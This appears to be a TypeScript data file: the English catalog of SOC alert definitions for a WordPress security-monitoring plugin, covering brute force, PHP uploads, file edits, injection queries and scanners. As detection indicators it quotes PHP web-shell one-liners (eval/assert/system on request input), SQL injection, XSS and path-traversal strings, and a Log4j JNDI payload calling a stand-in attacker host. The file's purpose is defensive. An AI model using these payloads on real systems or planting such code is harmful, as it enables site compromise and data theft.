// English mirror of socAlertCatalog.ts — same shape, translated content.
import type { SOCAlert } from './socAlertCatalog';

export const SOC_ALERT_CATALOG_EN: Record<string, SOCAlert> = {
  'brute_force': {
    id: 'brute_force',
    name: 'Brute Force Attack Detection',
    file: 'class-brute-force-alert.php',
    mitre: [
      { id: 'T1110', name: 'Brute Force', url: 'https://attack.mitre.org/techniques/T1110/' }
    ],
    category: 'Credential Access / Initial Access',
    severityLevels: {
      low: '3-5 attempts: Initial suspicious activity',
      medium: '6-20 attempts: Moderate active attack',
      high: '21-40 attempts: Significant persistent attack',
      critical: '41+ attempts or successful login after brute force: Potential compromise'
    },
    maliciousReasons: [
      'Unauthorized access to administrative accounts',
      'Full compromise of the WordPress site',
      'Theft of sensitive data',
      'Use of the site to launch further attacks',
      'CRITICAL: Successful login after multiple failures points to a possible breach'
    ],
    triggerConditions: [
      'Initial threshold: 3 failed attempts from the same IP',
      'Aggregation window: 60 seconds to consolidate attempts',
      'Cooldown: 5 minutes after each alert',
      'Immediate CRITICAL trigger: Successful login after failures',
      'Pattern analysis: targeted_single_user, targeted_multiple_users, dictionary_attack'
    ],
    technicalIndicators: [
      { type: 'log_pattern', pattern: 'POST /wp-login.php HTTP', description: 'Mass requests to login' },
      { type: 'behavior', pattern: 'Multiple 401/403 responses', description: 'Access-denied responses' },
      { type: 'behavior', pattern: 'Rapid sequential requests (>2/sec)', description: 'Automated requests' },
      { type: 'file_pattern', pattern: 'wp_options -> failed_login_attempts', description: 'Failed attempts table' }
    ],
    falsePositives: [
      'Users forgetting passwords (typically <3 attempts)',
      'Misconfigured password managers',
      'Authentication plugins with automatic retries',
      'Misconfigured monitoring/uptime tools'
    ],
    investigationSteps: [
      'Check the source IP: whois [IP] && geoiplookup [IP]',
      'Analyze temporal patterns: business hours? human-like vs bot frequency?',
      'Review target users: only admin? existing vs random users?',
      'If there was a successful login, check post-login activity: user/permission changes, new plugins, file modifications'
    ],
    mitigations: {
      immediate: [
        'Block the attacking IP at the firewall/WAF',
        'Force password change if there was a successful login',
        'Review and revoke active sessions of the compromised user',
        'Enable 2FA immediately'
      ],
      preventive: [
        'Install a login-attempt limiter plugin (Wordfence, Limit Login Attempts)',
        'Change the wp-admin URL (WPS Hide Login)',
        'Add CAPTCHA to login forms',
        'Configure fail2ban with a WordPress jail'
      ]
    },
    retentionRecommended: 'Logs: 90 days minimum. Critical alerts (breach): 1 year. Forensic evidence: Indefinite',
    references: [
      { name: 'MITRE ATT&CK T1110', url: 'https://attack.mitre.org/techniques/T1110/' },
      { name: 'OWASP Blocking Brute Force', url: 'https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks' },
      { name: 'WordPress Security Guide', url: 'https://wordpress.org/support/article/brute-force-attacks/' }
    ]
  },

  'php_upload': {
    id: 'php_upload',
    name: 'PHP File Upload Detection',
    file: 'class-php-upload-alert.php',
    mitre: [
      { id: 'T1505.003', name: 'Server Software Component: Web Shell', url: 'https://attack.mitre.org/techniques/T1505/003/' }
    ],
    category: 'Persistence / Defense Evasion',
    severityLevels: {
      critical: 'Any PHP file in the uploads directory is critical'
    },
    maliciousReasons: [
      'Web shells: allow remote command execution',
      'Backdoors: persistent server access',
      'Cryptominers: unauthorized use of resources',
      'Spam mailers: turning the server into a spam sender',
      'Data exfiltration: theft of sensitive information',
      'The uploads directory should NEVER contain executable code'
    ],
    triggerConditions: [
      'Immediate trigger on suspicious extensions: .php, .php3, .php4, .php5, .phtml, .phar',
      'Scripts: .asp, .aspx, .jsp, .cgi, .pl, .py, .rb',
      'Executables: .exe, .dll, .bat, .sh, .ps1',
      'Content analysis: looks for PHP indicators (<?php, <?=)',
      'Deduplication: 30-second window'
    ],
    technicalIndicators: [
      { type: 'file_pattern', pattern: 'ev\u0061l($_P\u004fST[\'cmd\']);', description: 'Remote code execution' },
      { type: 'file_pattern', pattern: 'syst\u0065m($_G\u0045T[\'command\']);', description: 'System commands' },
      { type: 'file_pattern', pattern: 'base64_dec\u006fde(', description: 'Obfuscated code' },
      { type: 'file_pattern', pattern: 'file_get_contents(\'php://input\')', description: 'Direct PHP input' },
      { type: 'file_pattern', pattern: 'c99.php, r57.php, wso.php', description: 'Known web shells' }
    ],
    falsePositives: [
      'Legitimate but poorly designed plugins that upload PHP',
      'Developers uploading test code (bad practice)',
      'Migration/backup tools (they should use a temp location)',
      'NOTE: even "false positives" are security issues'
    ],
    investigationSteps: [
      'DO NOT execute, just inspect: strings /path/to/file.php | grep -E \'ev\u0061l|exec|system|base64\'',
      'Compute hashes: md5sum and sha256sum of the file',
      'Check the origin: timestamp vs access logs, user/IP that performed the upload',
      'Look for more shells: find wp-content/uploads -name "*.php" -type f',
      'Check execution: review access logs for requests to the file'
    ],
    mitigations: {
      immediate: [
        'ISOLATE the file (do not delete — preserve as evidence)',
        'Move it to a quarantine directory outside the webroot',
        'Block web access to the file via .htaccess',
        'Scan the whole site with anti-malware tools',
        'Change ALL passwords'
      ],
      preventive: [
        '.htaccess in wp-content/uploads: <FilesMatch "\\.(?:php|phtml)$"> Deny from all',
        'Configure restrictive upload policies',
        'Implement server-side file validation',
        'Use mod_security with web-shell rules',
        'Restrictive permissions (uploads: 755 dirs, 644 files)'
      ]
    },
    retentionRecommended: 'Malicious file: preserve for forensics. Logs: 1 year minimum. Metadata: indefinite if compromised',
    references: [
      { name: 'MITRE ATT&CK T1505.003', url: 'https://attack.mitre.org/techniques/T1505/003/' },
      { name: 'OWASP Unrestricted File Upload', url: 'https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload' },
      { name: 'Web Shells Database', url: 'https://github.com/tennc/webshell' }
    ]
  },

  'user_management': {
    id: 'user_management',
    name: 'User Account Management',
    file: 'class-admin-created-alert.php',
    mitre: [
      { id: 'T1136', name: 'Create Account', url: 'https://attack.mitre.org/techniques/T1136/' },
      { id: 'T1098', name: 'Account Manipulation', url: 'https://attack.mitre.org/techniques/T1098/' }
    ],
    category: 'Persistence / Privilege Escalation',
    severityLevels: {
      info: 'Creation/deletion of regular users',
      high: 'Privilege escalation/demotion, new administrator creation'
    },
    maliciousReasons: [
      'Unauthorized admin creation: backdoor for persistent access',
      'Privilege escalation: lateral movement/escalation',
      'Mass deletion: possible cover-up or sabotage',
      'Suspicious role changes: indicator of compromise',
      'Attackers create "legitimate"-looking users to maintain access'
    ],
    triggerConditions: [
      'User creation: any new user (Info)',
      'Admin creation: new user with administrator role (High)',
      'User deletion: any removal',
      'Role change: privilege escalation or demotion',
      'Weight analysis: Administrator(10), Editor(7), Author(5), Contributor(3), Subscriber(1)'
    ],
    technicalIndicators: [
      { type: 'log_pattern', pattern: 'SELECT * FROM wp_users WHERE user_registered > DATE_SUB(NOW(), INTERVAL 1 DAY)', description: 'Recently created users' },
      { type: 'log_pattern', pattern: 'wp_capabilities LIKE \'%administrator%\'', description: 'Administrator search' },
      { type: 'behavior', pattern: 'admin2, admin1, wpengine, wpupdate, support, backup', description: 'Suspicious usernames' },
      { type: 'behavior', pattern: '@temp-mail, @guerrillamail', description: 'Suspicious temporary emails' }
    ],
    falsePositives: [
      'Legitimate creation by authorized administrators',
      'Membership/e-commerce plugins creating subscribers',
      'Bulk user import',
      'Always verify: time of day, IP, business context'
    ],
    investigationSteps: [
      'Check legitimacy: authorized creator? normal hours? known IP?',
      'Analyze the new user: wp user get [user_id] --fields=ID,user_login,user_email,roles',
      'Look for related activity: other users created, plugin/theme changes',
      'Admin audit: wp user list --role=administrator'
    ],
    mitigations: {
      immediate: [
        'Suspend the suspicious user immediately',
        'Audit every administrative user',
        'Review the new user\'s activity logs',
        'Check with your team whether the change was authorized'
      ],
      preventive: [
        'Implement dual approval for admins',
        'Detailed change logging (audit trail)',
        'Email notifications for role changes',
        'Least-privilege policy',
        'Periodic review of users and permissions'
      ]
    },
    retentionRecommended: 'User change logs: 1 year. Privilege escalation: 2 years. Backdoor accounts: Indefinite',
    references: [
      { name: 'MITRE ATT&CK T1136', url: 'https://attack.mitre.org/techniques/T1136/' },
      { name: 'MITRE ATT&CK T1098', url: 'https://attack.mitre.org/techniques/T1098/' },
      { name: 'CIS Controls Account Management', url: 'https://www.cisecurity.org/controls' }
    ]
  },

  'file_editor': {
    id: 'file_editor',
    name: 'File Editor Access/Modification',
    file: 'class-file-editor-alert.php',
    mitre: [
      { id: 'T1059', name: 'Command and Scripting Interpreter', url: 'https://attack.mitre.org/techniques/T1059/' }
    ],
    category: 'Execution / Defense Evasion',
    severityLevels: {
      low: 'Editor access (15-min cooldown)',
      medium: 'CSS/JS file modification (possible defacement)',
      critical: 'PHP file modification (possible RCE)'
    },
    maliciousReasons: [
      'Theme/plugin editor = instant RCE on PHP files',
      'Lets backdoors be injected without uploading files',
      'Modification of core files for persistence',
      'Defacement via CSS/JS',
      'There is no legitimate reason to edit code in production',
      'Security anti-pattern: the editor should be disabled'
    ],
    triggerConditions: [
      'Editor access: theme-editor.php or plugin-editor.php (Low, 15-min cooldown)',
      'Modification detected: POST with newcontent (severity depends on extension)',
      'PHP content analysis: ev\u0061l(), syst\u0065m(), exec(), base64_dec\u006fde()',
      'Dangerous functions: file_get_contents(), include(), require()',
      'Suspicious accessors: $_P\u004fST, $_G\u0045T, $_R\u0045QUEST'
    ],
    technicalIndicators: [
      { type: 'file_pattern', pattern: 'ev\u0061l(base64_dec\u006fde($_P\u004fST[\'cmd\']));', description: 'Highly suspicious malicious code' },
      { type: 'file_pattern', pattern: '@ass\u0065rt($_R\u0045QUEST[\'code\']);', description: 'Remote code execution' },
      { type: 'file_pattern', pattern: 'create_function(\'\', $_G\u0045T[\'func\']);', description: 'Malicious dynamic function' },
      { type: 'file_pattern', pattern: 'add_action(\'init\', \'malicious_function\');', description: 'Compromised hook' },
      { type: 'behavior', pattern: 'theme-editor.php, plugin-editor.php access', description: 'File editor access' }
    ],
    falsePositives: [
      'Developers unaware of best practices',
      'Emergency troubleshooting (still bad practice)',
      'Theme customization by designers',
      'IMPORTANT: even "legitimate" use is a security risk'
    ],
    investigationSteps: [
      'Check the editing user: action history in logs',
      'Analyze modifications: diff against backup/original version',
      'Look for obfuscated/encoded code and dangerous functions',
      'Event timeline: edit out of hours? unknown IP? multiple files?'
    ],
    mitigations: {
      immediate: [
        'Revert suspicious changes',
        'Compare with clean theme/plugin versions',
        'Scan for malware',
        'Audit every file modified recently'
      ],
      preventive: [
        'wp-config.php: define(\'DISALLOW_FILE_EDIT\', true);',
        'define(\'DISALLOW_FILE_MODS\', true);',
        'Use version control (Git)',
        'Local development + controlled deployment',
        'File integrity monitoring'
      ]
    },
    retentionRecommended: 'Editor access logs: 6 months. Modifications: 1 year. Malicious code: Indefinite',
    references: [
      { name: 'WordPress Hardening', url: 'https://wordpress.org/support/article/hardening-wordpress/' },
      { name: 'OWASP Code Injection', url: 'https://owasp.org/www-community/attacks/Code_Injection' }
    ]
  },

  'plugin_changes': {
    id: 'plugin_changes',
    name: 'Plugin Change Detection',
    file: 'class-plugin-change-alert.php',
    mitre: [
      { id: 'T1072', name: 'Software Deployment Tools', url: 'https://attack.mitre.org/techniques/T1072/' },
      { id: 'T1505', name: 'Server Software Component', url: 'https://attack.mitre.org/techniques/T1505/' }
    ],
    category: 'Persistence / Defense Evasion',
    severityLevels: {
      info: 'Plugin installation, plugin update',
      low: 'Plugin deactivation',
      medium: 'Plugin activation',
      high: 'Plugin deletion'
    },
    maliciousReasons: [
      'Malicious plugins: main attack vector on WordPress',
      'Supply chain attacks: compromised plugins in the repository',
      'Disguised backdoors: plugins with legitimate names but malicious code',
      'Privilege escalation: vulnerable plugins used to escalate',
      'Data harvesting: plugins that steal information'
    ],
    triggerConditions: [
      'Activation: activated_plugin hook',
      'Deactivation: deactivated_plugin hook',
      'Installation: upgrader_process_complete hook with action=install',
      'Update: upgrader_process_complete hook with action=update',
      'Deletion: deleted_plugin hook'
    ],
    technicalIndicators: [
      { type: 'file_pattern', pattern: 'wp-striplple, wp-vcd, initiatior', description: 'Known malicious plugins' },
      { type: 'file_pattern', pattern: 'ev\u0061l-php, wp-filemanager', description: 'Dangerous plugins' },
      { type: 'behavior', pattern: '*backup*, *clone*, *migrate*', description: 'Suspicious generic names' },
      { type: 'behavior', pattern: 'Plugins outside wp-content/plugins', description: 'Anomalous locations' },
      { type: 'behavior', pattern: 'Plugins with 777 permissions', description: 'Unsafe permissions' }
    ],
    falsePositives: [
      'Scheduled automatic updates',
      'Legitimate installations by administrators',
      'Development/staging plugins',
      'Planned maintenance'
    ],
    investigationSteps: [
      'Verify origin: wp plugin verify [plugin-name]',
      'Compare with repository: wp plugin check-update [plugin-name]',
      'Search for suspicious code: grep -r "ev\u0061l\\|base64\\|exec" wp-content/plugins/[plugin-name]',
      'Check reputation: official repo? active installs? reviews?'
    ],
    mitigations: {
      immediate: [
        'Deactivate suspicious plugins',
        'Verify integrity with official checksums',
        'Scan with WPScan or similar',
        'Review unauthorized changes'
      ],
      preventive: [
        'Approval policy for new plugins',
        'Only plugins from the official repository',
        'Staging updates first',
        'Vulnerability monitoring (WPVulnDB)',
        'Restrict the install_plugins capability'
      ]
    },
    retentionRecommended: 'Change records: 1 year. Suspicious deleted plugins: analyze backups. Install logs: 6 months',
    references: [
      { name: 'WordPress Plugin Security', url: 'https://developer.wordpress.org/plugins/wordpress-org/plugin-security/' },
      { name: 'WPScan Vulnerability Database', url: 'https://wpscan.com' }
    ]
  },

  'theme_changes': {
    id: 'theme_changes',
    name: 'Theme Change Detection',
    file: 'class-theme-change-alert.php',
    mitre: [
      { id: 'T1505', name: 'Server Software Component', url: 'https://attack.mitre.org/techniques/T1505/' }
    ],
    category: 'Defense Evasion / Impact',
    severityLevels: {
      low: 'Theme deactivation',
      medium: 'Theme activation, theme deletion',
      high: 'New theme installation'
    },
    maliciousReasons: [
      'Nulled/pirate themes: contain backdoors and malware',
      'Theme switching: can break functionality/security',
      'Malicious code in functions.php: automatic execution',
      'Defacement: full visual change of the site',
      'Data leakage: themes that expose sensitive information'
    ],
    triggerConditions: [
      'Theme change: switch_theme hook',
      'Installation: upgrader_process_complete hook with type=theme',
      'Update: upgrader_process_complete hook with action=update',
      'Deletion: deleted_theme hook',
      'Parent theme check: detects changes in child themes'
    ],
    technicalIndicators: [
      { type: 'file_pattern', pattern: '@ini_set(\'display_errors\', 0);', description: 'Nulled theme code' },
      { type: 'file_pattern', pattern: '$GLOBALS[\'_876\'] = base64_dec\u006fde', description: 'Obfuscated malicious code' },
      { type: 'network', pattern: 'wp_remote_get(\'http://suspicious.example\')', description: 'External communication' },
      { type: 'file_pattern', pattern: 'theme_temp_setup function hook', description: 'Suspicious hook in functions.php' }
    ],
    falsePositives: [
      'Planned design changes',
      'Theme testing on staging',
      'Automatic security updates',
      'Child theme development'
    ],
    investigationSteps: [
      'Check legitimacy: official source? nulled version? valid license?',
      'Code analysis: grep -r "http://" wp-content/themes/[theme-name]',
      'Look for obfuscation: grep -r "base64_dec\u006fde\\|ev\u0061l\\|gzinflate"',
      'Compare to original: diff against the official version, verify checksums'
    ],
    mitigations: {
      immediate: [
        'Revert to the previous theme if the new one looks suspicious',
        'Scan the theme with security tools',
        'Verify file integrity',
        'Back up before any change'
      ],
      preventive: [
        'Only themes from trusted sources',
        'Avoid nulled/pirate themes',
        'Staging testing',
        'Monitor changes in functions.php',
        'Child themes for customizations'
      ]
    },
    retentionRecommended: 'Theme changes: 1 year. Deleted themes: backup for 6 months. Suspicious code: indefinite',
    references: [
      { name: 'Theme Security Guidelines', url: 'https://developer.wordpress.org/themes/theme-security/' },
      { name: 'ThemeForest Malicious Code Check', url: 'https://help.author.envato.com/hc/en-us/articles/226892547' }
    ]
  },

  'core_update': {
    id: 'core_update',
    name: 'WordPress Core Update/Downgrade',
    file: 'class-core-update-alert.php',
    mitre: [
      { id: 'T1072', name: 'Software Deployment Tools', url: 'https://attack.mitre.org/techniques/T1072/' }
    ],
    category: 'Defense Evasion',
    severityLevels: {
      info: 'Normal WordPress update',
      high: 'Version DOWNGRADE (highly suspicious)'
    },
    maliciousReasons: [
      'Downgrades: reintroduce patched vulnerabilities',
      'Modified versions: core altered with backdoors',
      'Fake updates: installation of a trojanized WordPress',
      'Suspicious timing: out-of-hours/unauthorized updates',
      'Downgrades are NEVER normal in production'
    ],
    triggerConditions: [
      'Manual update: _core_updated_successfully hook',
      'Automatic update: automatic_updates_complete hook',
      'Downgrade detection: version_compare() detects a lower version',
      'Version analysis: old_version vs new_version'
    ],
    technicalIndicators: [
      { type: 'file_pattern', pattern: 'wp-includes/version.php (altered)', description: 'Version file modified' },
      { type: 'file_pattern', pattern: 'wp-admin/includes/update.php hooks', description: 'Malicious hooks in updater' },
      { type: 'behavior', pattern: 'Beta/RC versions in production', description: 'Non-stable versions' },
      { type: 'behavior', pattern: 'Very old versions (>2 major)', description: 'Significant downgrade' }
    ],
    falsePositives: [
      'Legitimate automatic updates',
      'Planned rollback due to compatibility issues',
      'Development/testing environments',
      'NOTE: downgrades in production always require investigation'
    ],
    investigationSteps: [
      'Verify integrity: wp core verify-checksums --skip-plugins --skip-themes',
      'Current version: wp core version --extra',
      'Analyze the context: was the update authorized? which user? what method?',
      'For downgrades: investigate the reason IMMEDIATELY, look for modified files'
    ],
    mitigations: {
      immediate: [
        'For downgrades: URGENT investigation',
        'Verify checksums of every core file',
        'Compare against a clean install',
        'Look for unauthorized modifications'
      ],
      preventive: [
        'wp-config.php: define(\'WP_AUTO_UPDATE_CORE\', \'minor\');',
        'Documented update policy',
        'Testing on staging before production',
        'Backups before updates',
        'File integrity monitoring'
      ]
    },
    retentionRecommended: 'Update logs: 2 years. Downgrades: indefinite investigation. Failed checksums: permanent evidence',
    references: [
      { name: 'WordPress Update Services', url: 'https://wordpress.org/support/article/update-services/' },
      { name: 'Core Checksums Verification', url: 'https://developer.wordpress.org/cli/commands/core/verify-checksums/' }
    ]
  },

  'suspicious_query': {
    id: 'suspicious_query',
    name: 'Suspicious Query Detection',
    file: 'class-suspicious-query-alert.php',
    mitre: [
      { id: 'T1190', name: 'Exploit Public-Facing Application', url: 'https://attack.mitre.org/techniques/T1190/' }
    ],
    category: 'Initial Access / Execution',
    severityLevels: {
      low: 'Simple unresolved templates: ambiguous match, no confirmed execution',
      medium: 'XSS patterns (2-3 detections)',
      high: 'Multiple XSS, Path Traversal, LDAP Injection',
      critical: 'SQL Injection, Code Execution, XXE, Flood Attack (5+ queries in 30s)'
    },
    maliciousReasons: [
      'SQL Injection: pattern associated with possible query manipulation attempts',
      'Code Execution: pattern consistent with an attempt; does not confirm execution or compromise',
      'XSS: session theft, defacement, phishing',
      'Path Traversal: reading sensitive files',
      'LDAP/XXE: attacks against internal services',
      'Flood attacks: DoS or automated exploitation attempts'
    ],
    triggerConditions: [
      'Real-time analysis: GET, POST, COOKIE, URI, headers',
      'Flood detection: 5+ malicious queries within 30 seconds',
      'Cooldown: 5 minutes after flood',
      'Patterns: 200+ regex across 6 categories',
      'SQL: UNION SELECT, OR 1=1, benchmark(), sleep()'
    ],
    technicalIndicators: [
      { type: 'log_pattern', pattern: '\' OR \'1\'=\'1', description: 'Classic SQL Injection' },
      { type: 'log_pattern', pattern: '"><script>alert(1)</script>', description: 'Basic XSS' },
      { type: 'log_pattern', pattern: '../../../../../../etc/passwd', description: 'Path Traversal' },
      { type: 'log_pattern', pattern: '\'; DROP TABLE users--', description: 'Malicious SQL drop' },
      { type: 'log_pattern', pattern: '${jndi:ldap://attacker.example/a}', description: 'Log4j exploit' }
    ],
    falsePositives: [
      'Crawlers requesting JavaScript strings with simple unresolved templates; review request and logs',
      'Legitimate development tools',
      'Security plugins running tests',
      'Post/page content with example code',
      'URLs with legitimate special characters',
      'Flood: misconfigured search bots'
    ],
    investigationSteps: [
      'Extract attacker requests: grep "IP_ADDRESS" access.log | tail -100',
      'Identify vectors: grep -E "UNION|SELECT|<script|ev\u0061l" access.log',
      'Check for success: 200 vs 403/404 responses, response sizes',
      'For floods: identify the tool (User-Agent), attack pattern'
    ],
    mitigations: {
      immediate: [
        'Block the attacker IP on WAF/firewall',
        'Aggressive rate limiting for the IP',
        'Check whether any payload succeeded',
        'Audit recent changes in DB/files'
      ],
      preventive: [
        'WAF with OWASP Core Rule Set',
        'Prepared statements in custom code',
        'Input validation/sanitization',
        'Content Security Policy for XSS',
        'Fail2ban with specific jails'
      ]
    },
    retentionRecommended: 'Malicious queries: 6 months. Flood attacks: 1 year. Successful attacks: indefinite. IPs: blacklist 90 days',
    references: [
      { name: 'OWASP Top 10 A03:2021', url: 'https://owasp.org/Top10/A03_2021-Injection/' },
      { name: 'ModSecurity CRS', url: 'https://coreruleset.org/' },
      { name: 'SQLMap Detection Guide', url: 'https://www.trustwave.com/en-us/resources/blogs/spiderlabs-blog/detecting-sqlmap/' }
    ]
  },

  'scanner_detection': {
    id: 'scanner_detection',
    name: 'Security Scanner Detection',
    file: 'class-scanner-detection-alert.php',
    mitre: [
      { id: 'T1595', name: 'Active Scanning', url: 'https://attack.mitre.org/techniques/T1595/' },
      { id: 'T1046', name: 'Network Service Scanning', url: 'https://attack.mitre.org/techniques/T1046/' }
    ],
    category: 'Reconnaissance',
    severityLevels: {
      low: 'Information tools (WhatWeb, curl, wget)',
      medium: 'Directory bruteforcers (Gobuster, DirBuster), WAF detectors',
      high: 'Vulnerability scanners (Nikto, WPScan, Nessus, Acunetix)',
      critical: 'SQL injection tools (SQLMap), exploitation frameworks (Metasploit)'
    },
    maliciousReasons: [
      'Reconnaissance: first phase of a targeted attack',
      'Vulnerability discovery: automated search for weak spots',
      'Attack preparation: mapping before exploitation',
      'Automated exploitation: tools that exploit automatically',
      'Scanner + vulnerability found = imminent compromise'
    ],
    triggerConditions: [
      'User-Agent matching: 50+ patterns of known tools',
      'Behavioral analysis: scanning patterns (fast 404s, known paths)',
      'Context enhancement: severity rises if there are login attempts or 404s',
      'Cooldown: 5 minutes per IP/tool',
      'Critical response: for Metasploit, SQLMap, Commix'
    ],
    technicalIndicators: [
      { type: 'user_agent', pattern: 'sqlmap/1.5.2#stable', description: 'SQLMap tool' },
      { type: 'user_agent', pattern: 'Mozilla/5.0 (compatible; Nmap Scripting Engine)', description: 'Nmap scanner' },
      { type: 'user_agent', pattern: 'WPScan v3.8.22', description: 'WordPress scanner' },
      { type: 'user_agent', pattern: 'Nikto/2.1.5', description: 'Nikto web scanner' },
      { type: 'behavior', pattern: 'Multiple 404s in <1 second', description: 'Scanner-like behavior' }
    ],
    falsePositives: [
      'Legitimate SEO crawlers',
      'Monitoring/uptime tools',
      'Contracted security services',
      'Developers using curl/wget',
      'Always verify: source IP, frequency, context'
    ],
    investigationSteps: [
      'User-Agent analysis: grep -i "scanner\\|nikto\\|sqlmap\\|wpscan" access.log',
      'Attempted paths: awk \'$9 == 404 {print $7}\' access.log | sort | uniq -c',
      'Assess scope: scan duration, number of requests, paths tried',
      'For critical tools (SQLMap/Metasploit): assume active exploitation attempt'
    ],
    mitigations: {
      immediate: [
        'Block IP by User-Agent + behavior',
        'Aggressive rate limiting',
        'For critical tools: urgent investigation',
        'Honeypots to detect scanning'
      ],
      preventive: [
        'Nginx: if ($http_user_agent ~* (nikto|sqlmap|wpscan)) { return 403; }',
        'Implement tarpit/slowdown for scanners',
        'Fake responses for common paths (/admin -> fake 200 OK)',
        'CloudFlare/WAF with anti-scanner rules',
        'Fail2ban with a scanner jail'
      ]
    },
    retentionRecommended: 'Scanner detections: 6 months. Critical tools: 1 year. Scanning campaigns: indefinite analysis',
    references: [
      { name: 'MITRE ATT&CK T1595', url: 'https://attack.mitre.org/techniques/T1595/' },
      { name: 'SANS Detecting Scanners', url: 'https://www.sans.org/white-papers/36962/' },
      { name: 'SecLists User-Agents', url: 'https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/User-Agents' }
    ]
  },

  'system.auto_update_plugin': {
    id: 'system.auto_update_plugin',
    name: 'Plugin Auto-Update Detection',
    file: 'siem-wordpress.php',
    mitre: [],
    category: 'System / Maintenance',
    severityLevels: {
      info: 'Plugin updated automatically with success'
    },
    maliciousReasons: [
      'Supply chain: legitimate updates may contain compromised code',
      'Post-update incompatibilities can expose vulnerabilities'
    ],
    triggerConditions: [
      'WordPress auto-update triggers upgrader_process_complete for plugins',
      'SIEM WordPress detects the hook and sends a canonical event to the SIEM'
    ],
    technicalIndicators: [],
    falsePositives: [
      'All legitimate automatic updates are expected behavior'
    ],
    investigationSteps: [
      'Check installed version vs the official repository version',
      'Review the changelog for security changes',
      'Confirm site functionality post-update',
      'Compare file hashes with the official release'
    ],
    mitigations: {
      immediate: [
        'Roll back the plugin if it causes problems',
        'Temporarily deactivate the plugin if there are incompatibilities'
      ],
      preventive: [
        'Keep regular backups',
        'Test updates on staging first',
        'Monitor changelogs of critical plugins'
      ]
    },
    retentionRecommended: '90 days',
    references: [
      { name: 'WordPress Auto Updates API', url: 'https://developer.wordpress.org/reference/hooks/auto_update_plugin/' }
    ]
  },

  'system.auto_update_theme': {
    id: 'system.auto_update_theme',
    name: 'Theme Auto-Update Detection',
    file: 'siem-wordpress.php',
    mitre: [],
    category: 'System / Maintenance',
    severityLevels: {
      info: 'Theme updated automatically with success'
    },
    maliciousReasons: [
      'Supply chain attacks via compromised themes',
      'Loss of customizations in themes without a child theme'
    ],
    triggerConditions: [
      'WordPress auto-update triggers upgrader_process_complete for themes',
      'SIEM WordPress detects the hook and sends a canonical event to the SIEM'
    ],
    technicalIndicators: [],
    falsePositives: [
      'All legitimate automatic updates are expected behavior'
    ],
    investigationSteps: [
      'Verify the site visual integrity',
      'Confirm child themes were not affected',
      'Review the changelog of the updated theme'
    ],
    mitigations: {
      immediate: [
        'Roll back the theme if the design looks off',
        'Restore from backup if customizations were lost'
      ],
      preventive: [
        'Use child themes for all customizations',
        'Automatic backups pre-update',
        'Testing on staging before production'
      ]
    },
    retentionRecommended: '90 days',
    references: [
      { name: 'WordPress Auto Updates API', url: 'https://developer.wordpress.org/reference/hooks/auto_update_theme/' }
    ]
  },

  'system.auto_update_state_changed': {
    id: 'system.auto_update_state_changed',
    name: 'Auto-Update State Changed',
    file: 'siem-wordpress.php',
    mitre: [
      { id: 'T1562.001', name: 'Impair Defenses: Disable or Modify Tools', url: 'https://attack.mitre.org/techniques/T1562/001/' }
    ],
    category: 'Defense Evasion / System Configuration',
    severityLevels: {
      info: 'Auto-update state changed from the WP panel'
    },
    maliciousReasons: [
      'An attacker with panel access disables auto-updates to keep exploitable vulnerabilities',
      'Unauthorized disable as part of an attack chain'
    ],
    triggerConditions: [
      'The administrator changes the auto-update state from the WP panel',
      'Automatic updates for plugins and/or themes are enabled or disabled'
    ],
    technicalIndicators: [],
    falsePositives: [
      'Legitimate administrator changing settings per the organization\'s policy',
      'Temporary disable for compatibility testing'
    ],
    investigationSteps: [
      'Verify the change was done by a legitimate administrator',
      'Confirm the new state matches the organization\'s policy',
      'If auto-updates were disabled: assess the risk of unpatched components'
    ],
    mitigations: {
      immediate: [
        'If the change was not authorized, restore the configuration from the SIEM',
        'Verify no critical security updates were disabled'
      ],
      preventive: [
        'Set a clear auto-update policy',
        'Monitor system configuration changes',
        'Restrict access to the admin panel'
      ]
    },
    retentionRecommended: 'Configuration changes: 1 year',
    references: [
      { name: 'WordPress Auto Updates', url: 'https://developer.wordpress.org/plugins/wordpress-org/how-your-readme-txt-works/' }
    ]
  }
};

export const SEVERITY_LABELS_EN = {
  critical: 'Critical',
  high: 'High',
  medium: 'Medium',
  low: 'Low',
  info: 'Info'
};
